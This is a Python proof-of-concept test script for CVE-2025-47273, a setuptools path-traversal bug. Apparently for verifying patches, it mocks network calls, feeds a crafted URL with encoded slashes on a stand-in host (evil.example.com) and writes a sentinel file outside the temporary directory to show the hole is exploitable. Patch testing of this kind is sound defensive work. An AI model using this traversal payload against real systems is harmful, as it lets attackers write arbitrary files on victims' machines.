"""
PoC for CVE-2025-47273 — setuptools < 78.1.1 path traversal.

The vulnerability is in PackageIndex._download_url(): it passes the
unquoted URL filename directly to os.path.join(tmpdir, name).  A
URL-encoded slash (%2F) in the last path component decodes to '/',
yielding an absolute path that escapes tmpdir.

This PoC exercises the real _download_url() code path (with mocked
network methods) so that any _sanitize() call added by a patch is
correctly exercised.  A patch that only modifies _download_url() but
forgets to define _sanitize() will be detected here (AttributeError).

Output: JSON to stdout, always exit 0.
"""
import json
import os
import sys
import tempfile

# The pipeline's Docker runner does not inject PYTHONPATH=/workspace, so the
# default import path resolves to the *installed* setuptools, not the patched
# repo under test.  We force /workspace to be the first search entry here and
# evict any already-cached setuptools modules so the import below picks up the
# workspace copy regardless of what was loaded during interpreter startup.
sys.path.insert(0, "/workspace")
for _k in [k for k in sys.modules if k == "setuptools" or k.startswith("setuptools.")]:
    del sys.modules[_k]


def _emit(harness_ok: bool, outcome: str, detail: str = "") -> None:
    print(json.dumps({
        "schema_version": "1.0",
        "harness_ok": harness_ok,
        "outcome": outcome,
        "detail": detail,
    }))


def main() -> None:
    try:
        from setuptools.package_index import PackageIndex
    except ImportError as exc:
        _emit(False, "error", f"import failed: {exc}")
        sys.exit(0)

    evil_url = "http://evil.example.com/%2Ftmp%2Fcve_2025_47273_sentinel.txt"

    with tempfile.TemporaryDirectory(prefix="safe_dl_") as tmpdir:
        sentinel_path = "/tmp/cve_2025_47273_sentinel.txt"
        if os.path.exists(sentinel_path):
            os.remove(sentinel_path)

        # Minimal PackageIndex instance — skip __init__ to avoid network setup.
        # _download_url() only accesses self._download_vcs / self._download_other
        # (and self._sanitize if the patch adds it), so no other attrs are needed.
        pi = PackageIndex.__new__(PackageIndex)

        captured = []

        def fake_download_vcs(url, filename):
            return None  # not a VCS URL

        def fake_download_other(url, filename):
            captured.append(filename)
            return filename  # pretend download succeeded; no real I/O

        pi._download_vcs = fake_download_vcs
        pi._download_other = fake_download_other

        try:
            pi._download_url(evil_url, tmpdir)
        except AttributeError as exc:
            # A patch called self._sanitize() but forgot to define the method.
            _emit(True, "vulnerable",
                  f"patch references undefined method — {exc}")
            return
        except Exception as exc:
            _emit(False, "error", f"_download_url raised unexpectedly: {exc}")
            return

        if not captured:
            _emit(False, "error",
                  "_download_url did not invoke any download helper")
            return

        resolved = captured[0]
        safe = os.path.abspath(tmpdir)
        within = os.path.abspath(resolved).startswith(safe + os.sep)

        if within:
            _emit(True, "blocked",
                  f"path stayed in tmpdir: {resolved!r} — patch applied")
            return

        # Path escaped — demonstrate the write to prove exploitability.
        try:
            with open(resolved, "w") as fh:
                fh.write("CVE-2025-47273 exploited\n")
        except OSError as exc:
            _emit(True, "vulnerable",
                  f"path escaped tmpdir but write blocked by OS ({exc}); "
                  f"resolved={resolved!r}")
            return

        _emit(True, "vulnerable",
              f"wrote sentinel to {resolved!r} (outside tmpdir {tmpdir!r})")


main()
